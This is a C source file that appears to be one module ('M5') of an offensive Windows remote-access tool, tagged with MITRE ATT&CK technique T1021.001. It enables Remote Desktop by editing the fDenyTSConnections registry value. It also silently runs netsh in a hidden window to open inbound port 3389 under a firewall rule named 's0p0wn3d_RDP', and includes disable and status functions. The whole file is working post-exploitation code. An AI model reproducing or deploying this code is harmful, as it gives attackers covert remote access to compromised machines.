/*
 * rdp.c — Remote Desktop Control (M5)
 *
 * ATT&CK: T1021.001 (Remote Desktop Protocol)
 */

#include "rdp.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>

#define RDP_REG_PATH "SYSTEM\\CurrentControlSet\\Control\\Terminal Server"
#define RDP_REG_VALUE "fDenyTSConnections"
#define RDP_FW_RULE "s0p0wn3d_RDP"

static int exec_cmd_silent(const char *cmd)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wchar_t wcmd[2048];
    MultiByteToWideChar(CP_ACP, 0, cmd, -1, wcmd, 2048);

    if (!CreateProcessW(NULL, wcmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
        return -1;

    WaitForSingleObject(pi.hProcess, 15000);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return (int)exit_code;
}

int rdp_enable(void)
{
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, RDP_REG_PATH,
                                0, KEY_SET_VALUE, &hKey);
    if (result != ERROR_SUCCESS) {
        fprintf(stderr, "[rdp] failed to open registry key: %ld\n", result);
        return -1;
    }

    DWORD value = 0;
    result = RegSetValueExA(hKey, RDP_REG_VALUE, 0, REG_DWORD,
                            (const BYTE *)&value, sizeof(value));
    RegCloseKey(hKey);

    if (result != ERROR_SUCCESS) {
        fprintf(stderr, "[rdp] failed to set registry value: %ld\n", result);
        return -1;
    }

    exec_cmd_silent(
        "netsh advfirewall firewall add rule "
        "name=\"" RDP_FW_RULE "\" "
        "dir=in protocol=tcp localport=3389 action=allow");

    printf("[rdp] RDP enabled (port 3389 open)\n");
    return 0;
}

int rdp_disable(void)
{
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, RDP_REG_PATH,
                                0, KEY_SET_VALUE, &hKey);
    if (result != ERROR_SUCCESS) return -1;

    DWORD value = 1;
    result = RegSetValueExA(hKey, RDP_REG_VALUE, 0, REG_DWORD,
                            (const BYTE *)&value, sizeof(value));
    RegCloseKey(hKey);

    exec_cmd_silent(
        "netsh advfirewall firewall delete rule "
        "name=\"" RDP_FW_RULE "\"");

    printf("[rdp] RDP disabled\n");
    return (result == ERROR_SUCCESS) ? 0 : -1;
}

int rdp_status(void)
{
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, RDP_REG_PATH,
                                0, KEY_QUERY_VALUE, &hKey);
    if (result != ERROR_SUCCESS) return -1;

    DWORD value = 1;
    DWORD size = sizeof(value);
    result = RegQueryValueExA(hKey, RDP_REG_VALUE, NULL, NULL,
                              (BYTE *)&value, &size);
    RegCloseKey(hKey);

    if (result != ERROR_SUCCESS) return -1;
    return (value == 0) ? 1 : 0;
}
